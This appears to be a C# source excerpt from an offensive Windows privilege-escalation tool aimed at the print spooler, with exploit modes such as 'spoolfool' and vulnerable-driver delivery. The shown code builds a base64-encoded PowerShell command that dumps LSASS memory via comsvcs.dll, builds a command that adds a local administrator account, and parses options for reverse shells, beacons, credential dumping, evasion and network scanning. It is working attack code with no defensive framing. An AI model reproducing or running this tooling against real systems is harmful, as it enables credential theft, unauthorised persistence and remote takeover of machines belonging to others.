        // MiniDump lsass via comsvcs.dll (needs the full token's SeDebugPrivilege).
        // base64 so no quote-escaping fights with the cmd.exe /c wrapper.
        string ps = "$p=(Get-Process lsass).Id;" +
                    "rundll32 C:\\Windows\\System32\\comsvcs.dll MiniDump $p C:\\Users\\Public\\~lsass.dmp full";
        return "powershell -nop -enc " + PsEnc(ps);
    }

    static string AddUserCommand(string userPass)
    {
        var p = userPass.Split(new char[] { ':' }, 2);
        string u = p[0], pw = p.Length > 1 ? p[1] : "P@ssw0rd!";
        return "net user " + u + " \"" + pw + "\" /add & net localgroup Administrators " + u + " /add";
    }

    // =====================================================================
    // Args
    // =====================================================================

    class Opts
    {
        public bool Help, Confirm, Machine, Cleanup, DumpCreds, DumpLsass, Quiet, ContinueOnFail, Evasion, FullToken;
        public string Exploit;   // null = none, "classic", "all", "gdl", "spoolfool"
        public string Command = "whoami /all";
        public string Shell;     // "ip:port" or null
        public string Beacon;    // path or null
        public string AddUser;   // "user:pass" or null
        public string Scan;      // CIDR for remote detection (null = none)
        public string Byovd;     // "\\server\share" remote printer (BYOVD delivery)
        public string ByovdCreds; // "user:pass" for the SMB connection
        public string InstallDriver; // "acid"/"lexmark" — install embedded BYOVD driver locally
    }

    static Opts ParseArgs(string[] a)
    {
        var o = new Opts();
        for (int i = 0; i < a.Length; i++)
        {
            switch (a[i])
            {
                case "-h": case "--help": o.Help = true; break;
                case "--confirm-exploit": o.Confirm = true; break;
                case "--machine": o.Machine = true; break;
                case "--cleanup": o.Cleanup = true; break;
                case "--dump-creds": o.DumpCreds = true; break;
                case "--dump-lsass": o.DumpLsass = true; break;
                case "--full-token": o.FullToken = true; break;
                case "--quiet": o.Quiet = true; break;
                case "--continue-on-fail": o.ContinueOnFail = true; break;
                case "--evasion": o.Evasion = true; break;
                case "--shell":
                    if (i + 1 < a.Length) o.Shell = a[++i];
                    break;
                case "--beacon":
                    if (i + 1 < a.Length) o.Beacon = a[++i];
                    break;
                case "--add-user":
                    if (i + 1 < a.Length) o.AddUser = a[++i];
                    break;
                case "--scan":
                    if (i + 1 < a.Length) o.Scan = a[++i];
                    break;
                case "--byovd":
                    if (i + 1 < a.Length) o.Byovd = a[++i];
                    break;
                case "--byovd-creds":
                    if (i + 1 < a.Length) o.ByovdCreds = a[++i];
                    break;
                case "--install-driver":
                    if (i + 1 < a.Length) o.InstallDriver = a[++i];
                    break;
                case "--exploit":
                    if (i + 1 < a.Length) o.Exploit = a[++i];
                    break;
                case "--command":
                    if (i + 1 < a.Length) o.Command = a[++i];
                    break;
            }
        }
        // convenience flags override the command
        if (o.Shell != null)
        {
            var hp = o.Shell.Split(new char[] { ':' }, 2);
            int port;
            int.TryParse(hp.Length > 1 ? hp[1] : "4444", out port);
            o.Command = ReverseShellCommand(hp[0], port);
        }
        else if (o.Beacon != null)
            o.Command = o.Beacon;
        else if (o.DumpCreds)
            o.Command = DumpCredsCommand();
        else if (o.DumpLsass)
            o.Command = DumpLsassCommand();
        else if (o.AddUser != null)
            o.Command = AddUserCommand(o.AddUser);
        return o;
    }
}
